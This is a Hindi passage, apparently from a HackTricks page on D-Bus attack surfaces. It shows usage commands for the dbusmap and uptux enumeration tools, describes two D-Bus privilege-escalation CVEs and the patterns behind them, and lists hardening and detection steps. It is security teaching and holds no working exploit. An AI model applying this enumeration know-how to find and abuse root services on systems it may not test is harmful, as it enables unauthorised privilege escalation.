`busctl`/`gdbus` के साथ बड़े D-Bus अटैक सरफेस का मैन्युअल एन्यूमरेशन करना जल्दी ही थकाऊ हो जाता है। पिछले कुछ वर्षों में जारी की गई दो छोटी FOSS उपयोगिताएँ रेड-टीम या CTF अभियानों के दौरान काम तेज़ कर सकती हैं:

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap (“D-Bus के लिए Nmap”)
* लेखक: @taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* C में लिखा गया; एकल स्टैटिक बाइनरी (<50 kB), जो हर ऑब्जेक्ट पाथ को स्कैन करती है, `Introspect` XML प्राप्त करती है और उसे मालिकाना PID/UID से मैप करती है।<sup>[[5]](#references)</sup>
* उपयोगी फ़्लैग:
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* यह टूल असुरक्षित वेल-नोन नामों को `!` से चिह्नित करता है, जिससे तुरंत उन सेवाओं का पता चलता है जिन्हें आप *अपने नियंत्रण में ले* सकते हैं, या उन मेथड कॉल्स का जो गैर-विशेषाधिकार प्राप्त शेल से पहुँच योग्य हैं।

### uptux.py
* लेखक: @initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* केवल Python में लिखी गई स्क्रिप्ट, जो systemd यूनिट में *लिखने योग्य* पाथ **और** अत्यधिक अनुमतिपूर्ण D-Bus पॉलिसी फ़ाइलें (जैसे `send_destination="*"`) ढूँढ़ती है।<sup>[[6]](#references)</sup>
* त्वरित उपयोग:
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* D-Bus मॉड्यूल नीचे दी गई डायरेक्टरी खोजता है और ऐसी सेवाओं को चिह्नित करता है जिन्हें सामान्य उपयोगकर्ता द्वारा नक़ली रूप दिया जा सकता है या हाईजैक किया जा सकता है:
  * `/etc/dbus-1/system.d/` और `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/` (वेंडर ओवरराइड)

---

## <span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>उल्लेखनीय D-Bus विशेषाधिकार-वृद्धि बग (2024-2025)

हाल ही में प्रकाशित CVE पर नज़र रखने से कस्टम कोड में इसी तरह के असुरक्षित पैटर्न पहचानने में मदद मिलती है। हाल के दो अच्छे उदाहरण हैं:<sup>[[2]](#references)[[3]](#references)</sup>

| वर्ष | CVE | घटक | मूल कारण | आक्रामक सुरक्षा का सबक |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | रूट के रूप में चलने वाली सेवा ने एक D-Bus इंटरफ़ेस उपलब्ध कराया था, जिसे बिना विशेषाधिकार वाले उपयोगकर्ता फिर से कॉन्फ़िगर कर सकते थे—इसमें हमलावर-नियंत्रित मैक्रो व्यवहार लोड करना भी शामिल था। | अगर कोई डेमन सिस्टम बस पर **डिवाइस/प्रोफ़ाइल/कॉन्फ़िगरेशन प्रबंधन** उपलब्ध कराता है, तो लिखने योग्य कॉन्फ़िगरेशन और मैक्रो सुविधाओं को केवल "सेटिंग्स" नहीं, बल्कि कोड निष्पादन के साधन मानें। |
| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | रूट के रूप में चलने वाला एक संगतता प्रॉक्सी अनुरोधों को बैकएंड सेवाओं तक इस तरह भेजता था कि मूल कॉलर का सुरक्षा संदर्भ बरकरार नहीं रहता था, इसलिए बैकएंड प्रॉक्सी पर UID 0 के रूप में भरोसा करते थे। | **प्रॉक्सी / ब्रिज / संगतता** D-Bus सेवाओं को अलग प्रकार की बग मानें: अगर वे विशेषाधिकार-युक्त कॉल आगे भेजती हैं, तो जाँचें कि कॉलर का UID/Polkit संदर्भ बैकएंड तक कैसे पहुँचता है। |

ध्यान देने योग्य पैटर्न:
1. सेवा **सिस्टम बस पर रूट के रूप में चलती है**।
2. या तो **कोई प्राधिकरण जाँच नहीं** होती, या जाँच **गलत विषय** के आधार पर की जाती है।
3. पहुँच योग्य मेथड अंततः सिस्टम की स्थिति बदलता है: पैकेज इंस्टॉल करना, उपयोगकर्ता/समूह बदलना, बूटलोडर कॉन्फ़िगरेशन, डिवाइस प्रोफ़ाइल अपडेट, फ़ाइलें लिखना या सीधे कमांड निष्पादित करना।

यह पुष्टि करने के लिए कि कोई मेथड पहुँच योग्य है या नहीं, `dbusmap --enable-probes` या मैन्युअल `busctl call` का उपयोग करें; फिर सेवा की पॉलिसी XML और Polkit कार्रवाइयों की जाँच करके समझें कि वास्तव में **किस विषय** को प्राधिकृत किया जा रहा है।

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>सुरक्षा सुदृढ़ीकरण और पहचान के त्वरित उपाय

* सभी के लिए लिखने योग्य या *भेजने/प्राप्त करने* की अनुमति वाली खुली पॉलिसियाँ खोजें:
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* खतरनाक मेथड्स के लिए Polkit अनिवार्य करें – यहाँ तक कि *रूट* प्रॉक्सी को भी अपना PID देने के बजाय *कॉलर* का PID `polkit_authority_check_authorization_sync()` को देना चाहिए।
* लंबे समय तक चलने वाले हेल्पर्स के विशेषाधिकार छोड़ें (बस से जुड़ने के बाद नेमस्पेस बदलने के लिए `sd_pid_get_owner_uid()` का उपयोग करें)।
* अगर आप किसी सेवा को हटा नहीं सकते, तो कम-से-कम उसका दायरा किसी समर्पित Unix समूह तक *सीमित* करें और उसकी XML पॉलिसी में पहुँच प्रतिबंधित करें।
* ब्लू टीम: `busctl capture > /var/log/dbus_$(date +%F).pcapng` के साथ सिस्टम बस को कैप्चर करें और विसंगतियों का पता लगाने के लिए उसे Wireshark में इंपोर्ट करें।

---

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Ubuntu Desktop में USBCreator D-Bus विशेषाधिकार वृद्धि](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752: D-Bus सेवा किसी भी बिना विशेषाधिकार वाले उपयोगकर्ता को कॉन्फ़िगरेशन की अनुमति देती है](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy: Deepin D-Bus प्रॉक्सी सेवा में प्रमाणीकरण बाइपास (CVE-2025-23222)](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus - विकिपीडिया](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap - "D-Bus के लिए Nmap"](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - D-Bus प्रलेखन](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
